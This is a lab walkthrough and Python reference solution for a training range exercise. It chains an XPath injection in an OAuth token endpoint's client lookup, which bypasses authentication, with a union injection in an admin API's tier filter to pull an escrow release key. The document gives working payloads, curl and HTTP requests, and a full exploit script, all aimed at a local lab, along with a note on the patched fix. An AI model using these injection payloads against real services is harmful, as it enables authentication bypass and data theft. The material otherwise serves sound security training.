# REST-INS-01 · Reseller client credentials to an escrow key

**Goal:** read the per-reset release key of the escrow agreement that secures Northwind Channel Partners' rebates.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** `POST http://127.0.0.1:8780/api/v2/oauth/token`, then
`GET http://127.0.0.1:8780/api/v2/partners/admin/accounts`.
**Chain:** a page only report authors see (way in) → authentication bypass on the token endpoint (REST) → the
reseller admin API (REST) → data extraction through its tier filter (REST).

1. **Way in.** Sign in to the portal as `leo.martins` and open **Admin → Integrations** (`/admin/integrations`).
   Ordinary employees get 403 there.

   ```bash
   CSRF=$(curl -s -c jar -b jar http://127.0.0.1:8780/login | sed -nE 's/.*name="csrf_token" value="([^"]+)".*/\1/p')
   curl -s -c jar -b jar -o /dev/null --data-urlencode username=leo.martins --data-urlencode 'password=NexaCorp!2026' \
        --data-urlencode "csrf_token=$CSRF" http://127.0.0.1:8780/login
   ```

   ```bash
   curl -s -b jar http://127.0.0.1:8780/admin/integrations
   ```

   The table lists five API clients with their owner, grant, scope and status, but no secrets. One active client,
   `rsl-northwind-sync` (Northwind Channel Partners: account sync, reseller RSL-07), has the scope
   `partners:admin`. The page names the token endpoint, `/api/v2/oauth/token` (OAuth 2.0 client credentials), and
   `/api/v2/openapi.json` documents it and `GET /partners/admin/accounts`.
2. **Authentication bypass.** Ask for a token with a wrong secret:

   ```http
   POST /api/v2/oauth/token HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: application/x-www-form-urlencoded

   grant_type=client_credentials&client_id=rsl-northwind-sync&client_secret=not-the-secret
   ```

   The answer is `401 {"error": "invalid_client", "error_description": "Client authentication failed."}`. A quote
   in client_id gives the same answer, and `x' or 'a'='a` too: the lookup must match exactly one client. The secret
   cannot be used: it only reaches the lookup as its SHA-256 hash. Make the client id end the literal and add an
   `or` whose other side is always false:

   ```http
   POST /api/v2/oauth/token HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: application/x-www-form-urlencoded

   grant_type=client_credentials&client_id=rsl-northwind-sync%27%20or%20%27a%27%3D%27b&client_secret=not-the-secret
   ```

   ```bash
   curl -s --data grant_type=client_credentials --data-urlencode "client_id=rsl-northwind-sync' or 'a'='b" \
        --data client_secret=not-the-secret http://127.0.0.1:8780/api/v2/oauth/token
   ```

   The lookup reads `client[@id='rsl-northwind-sync' or 'a'='b' and secret-hash='…' and @status='active']`. `and`
   binds tighter than `or`, so the secret check now belongs to the `'a'='b'` branch, and only Northwind's client
   matches. The answer is `{"access_token": "nxc_…", "token_type": "Bearer", "expires_in": 3600, "scope":
   "partners:admin"}`. (HTTP Basic works the same way, with the client id URL-encoded as the user name.)
3. **The reseller admin API.** Use the token:

   ```http
   GET /api/v2/partners/admin/accounts HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <access_token>
   ```

   ```bash
   curl -s -H "Authorization: Bearer $ACCESS" http://127.0.0.1:8780/api/v2/partners/admin/accounts
   ```

   `reseller` is `{"id": "RSL-07", "name": "Northwind Channel Partners", "escrow": "ESC-RSL-0712"}`, and
   `accounts` lists six customer accounts, each as `{"object": "account", "number": …, "tier": …, …}`.
   `?tier=Gold` narrows the list.
4. **Data extraction.** `?tier=x'` gives `500 internal`: the tier is a quoted literal too. Each record is
   serialized with its element name (`object`), its attributes and its text children, so close the step and add
   the escrow agreement with a union. `//*[@id='ESC-RSL-0712']` finds it without knowing where it is stored:

   ```http
   GET /api/v2/partners/admin/accounts?tier=x%27%5D%20%7C%20%2F%2F%2A%5B%40id%3D%27ESC-RSL-0712 HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <access_token>
   ```

   ```bash
   curl -s -G -H "Authorization: Bearer $ACCESS" --data-urlencode "tier=x'] | //*[@id='ESC-RSL-0712" \
        http://127.0.0.1:8780/api/v2/partners/admin/accounts
   ```

   The query becomes `/crm/channel/reseller[@client='rsl-northwind-sync']/account[@tier='x'] |
   //*[@id='ESC-RSL-0712']`, and `accounts` holds one record: `{"object": "agreement", "id": "ESC-RSL-0712",
   "release_key": "RK-…", "reseller": "RSL-07", …}`. That is the release key; the lab is solved. (To map the
   document instead, `x'] | /crm/*[name()!='` lists the top-level elements by name.)
5. The patched build binds the client id and the secret's hash: step 2 gets `invalid_client`. Its tier filter only
   accepts Gold, Silver or Registered and binds it.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""REST-INS-01 reference solution: reseller client credentials to an escrow release key.

1. Page: sign in to the portal as leo.martins (report author) and open Admin > Integrations. It lists the API
   clients without their secrets; one active client has the partners:admin scope (a reseller's account sync), and
   the page names the token endpoint.
2. REST, authentication bypass: POST /api/v2/oauth/token (client credentials). The client lookup pastes client_id
   into its predicate, so `<client id>' or 'a'='b` matches that one client without its secret, and the portal
   issues a partners:admin token for it.
3. REST, data extraction: GET /api/v2/partners/admin/accounts with that token names the reseller's escrow
   agreement. tier= is pasted into a quoted literal too: `x'] | //*[@id='<escrow id>` adds the agreement to the
   result, and the generic record serializer returns its release key.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "REST-INS-01"
USERNAME = "leo.martins"
SCOPE = "partners:admin"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    """A cookie session for the portal pages, a bearer token for the API."""

    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.pages = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.api = urllib.request.build_opener()

    def call(self, method, path, body=None, content_type=None, page=False):
        headers = {"Accept": "text/html" if page else "application/json"}
        if self.token and not page:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        try:
            with (self.pages if page else self.api).open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")


def as_json(text):
    try:
        return json.loads(text)
    except ValueError:
        return {}


def text_of(cell):
    return html.unescape(re.sub(r"<[^>]+>", " ", cell)).split()


def clients_on_page(page):
    """(client id, scope, status) for each row of the API clients table."""
    rows = []
    for row in re.findall(r"<tr>(.*?)</tr>", page, re.S):
        cells = re.findall(r"<td[^>]*>(.*?)</td>", row, re.S)
        if len(cells) < 6:
            continue
        client = re.search(r'<span class="cell-sub mono">([^<]+)</span>', cells[0])
        rows.append((html.unescape(client.group(1)) if client else "", " ".join(text_of(cells[3])),
                     " ".join(text_of(cells[5])).lower()))
    return rows


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)

    # 1. The Integrations page (report authors only): client ids, scopes and the token endpoint.
    status, text = c.call("GET", "/login", page=True)
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', text)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"username": USERNAME, "password": args.password, "csrf_token": csrf.group(1)})
    status, text = c.call("POST", "/login", form, "application/x-www-form-urlencoded", page=True)
    if status != 200 or 'name="password"' in text:
        finish(False, reason=f"portal sign-in failed (HTTP {status})")
    status, page = c.call("GET", "/admin/integrations", page=True)
    if status != 200:
        finish(False, reason=f"the Integrations page does not open (HTTP {status})")
    clients = clients_on_page(page)
    target = next((cid for cid, scope, state in clients if SCOPE in scope.split() and "active" in state), None)
    endpoint = re.search(r"Token endpoint: <code>([^<]+)</code>", page)
    if not target or not endpoint:
        finish(False, reason=f"no active {SCOPE} client or token endpoint on the page ({clients})")
    endpoint = endpoint.group(1)
    log(f"{len(clients)} API clients; {target} has {SCOPE}; token endpoint {endpoint}")

    def token_for(client_id, secret):
        body = urllib.parse.urlencode({"grant_type": "client_credentials", "client_id": client_id,
                                       "client_secret": secret})
        status, text = c.call("POST", endpoint, body, "application/x-www-form-urlencoded")
        return status, as_json(text)

    # 2. Authentication bypass on the client lookup.
    status, body = token_for(target, "not-the-secret")
    log(f"{target} with a wrong secret: HTTP {status} {body.get('error')}")
    status, body = token_for(f"{target}' or 'a'='b", "not-the-secret")
    if status != 200 or not body.get("access_token"):
        finish(False, reason=f"the client lookup was not bypassed (HTTP {status}: {body.get('error')})")
    c.token = body["access_token"]
    log(f"access token issued, scope {body.get('scope')}")

    # 3. Data extraction through the tier filter.
    status, text = c.call("GET", "/api/v2/partners/admin/accounts")
    listing = as_json(text)
    reseller = listing.get("reseller") or {}
    escrow = reseller.get("escrow")
    if status != 200 or not escrow:
        finish(False, reason=f"the reseller accounts did not load (HTTP {status})")
    log(f"reseller {reseller.get('id')} ({reseller.get('name')}): {listing.get('count')} accounts, escrow {escrow}")
    tier = f"x'] | //*[@id='{escrow}"
    status, text = c.call("GET", "/api/v2/partners/admin/accounts?tier=" + urllib.parse.quote(tier, safe=""))
    records = as_json(text).get("accounts") or []
    agreement = next((r for r in records if isinstance(r, dict) and r.get("id") == escrow), None)
    if status != 200 or not agreement or not agreement.get("release_key"):
        finish(False, reason=f"the escrow agreement was not added to the result (HTTP {status}: {text[:160]})")
    log(f"tier={tier}: {agreement.get('object')} {escrow}, release key {agreement['release_key']}")
    finish(True, escrow_release_key=agreement["release_key"], agreement=escrow, client=target)


if __name__ == "__main__":
    main()
```
